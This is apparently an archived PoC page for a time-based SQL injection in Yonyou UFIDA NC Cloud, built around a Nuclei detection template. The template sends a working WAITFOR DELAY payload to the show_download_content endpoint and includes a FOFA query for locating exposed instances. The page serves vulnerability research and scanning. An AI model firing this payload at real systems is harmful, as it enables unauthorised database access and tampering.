---
title: 'yonyou-ufida-cloud-sqli: UFIDA NC Cloud - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou-ufida-cloud-sqli
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-ufida-nc-cloud-sqli.yaml
biupoc_url: https://poc.biu.life/ti/vbMYVkRjDbW0JXqvKGZiy5BCLc-WUHdbUtZVVouZgU4U7HAqqn-aw8hCfI_U7MhKHyuENe0nT3O3b2xGWwNGi3iUCgRpZDcbeEo-AQY
references:
- https://s4e.io/tools/nc-cloud-sql-injection
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-cloud-businessrefaction-sqli.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-cloud-ExportUfoFormatAction-sqli.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-cloud-repaddtotaskaction-sqli.yaml
- https://vulncheck.com/advisories/yonyou-ufida-nc-beanshell-code-injection
- https://www.sentinelone.com/vulnerability-database/cve-2026-1179/
- https://www.sentinelone.com/vulnerability-database/cve-2025-15424/
---

# yonyou-ufida-cloud-sqli: UFIDA NC Cloud - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vbMYVkRjDbW0JXqvKGZiy5BCLc-WUHdbUtZVVouZgU4U7HAqqn-aw8hCfI_U7MhKHyuENe0nT3O3b2xGWwNGi3iUCgRpZDcbeEo-AQY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou-ufida-cloud-sqli
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The NC-Cloud system's show_download_content interface has a SQL injection vulnerability, which allows attackers to manipulate the database through maliciously constructed SQL statements, resulting in data leaks, tampering or destruction, and seriously threatening system security.

## PoC

```yaml
id: yonyou-ufida-cloud-sqli

info:
  name: UFIDA NC Cloud - SQL Injection
  author: s4e-io
  severity: high
  description: |
    The NC-Cloud system's show_download_content interface has a SQL injection vulnerability, which allows attackers to manipulate the database through maliciously constructed SQL statements, resulting in data leaks, tampering or destruction, and seriously threatening system security.
  reference:
    - https://blog.csdn.net/xc_214/article/details/141884644
  metadata:
    max-request: 1
    verified: true
    fofa-query: app="用友-NC-Cloud"
  tags: time-based-sqli,sqli,yonyou,ufida,vuln

http:
  - raw:
      - |
        @timeout: 30s
        GET /ebvp/infopub/show_download_content;.js?id=1';WAITFOR+DELAY+'0:0:6'-- HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'duration>=6'
          - 'status_code == 500'
          - 'contains(tolower(body), "yonyou")'
        condition: and
# digest: 4b0a00483046022100a1918e0542c8fb96c8dccda487ed7ba5b6b3c1ac9e21240fc0dbb529fa6ec7f402210098ee2429bb5e19ee0e076ad8605586fe8549dd7cdcb8473f02f471c61e7a6da9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-ufida-cloud-sqli-ufida-nc-cloud-sql-injection.yaml`](../../pocs/2025/2025_yonyou-ufida-cloud-sqli-ufida-nc-cloud-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-ufida-nc-cloud-sqli.yaml
- https://s4e.io/tools/nc-cloud-sql-injection
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-cloud-businessrefaction-sqli.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-cloud-ExportUfoFormatAction-sqli.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-cloud-repaddtotaskaction-sqli.yaml
- https://vulncheck.com/advisories/yonyou-ufida-nc-beanshell-code-injection
- https://www.sentinelone.com/vulnerability-database/cve-2026-1179/
- https://www.sentinelone.com/vulnerability-database/cve-2025-15424/
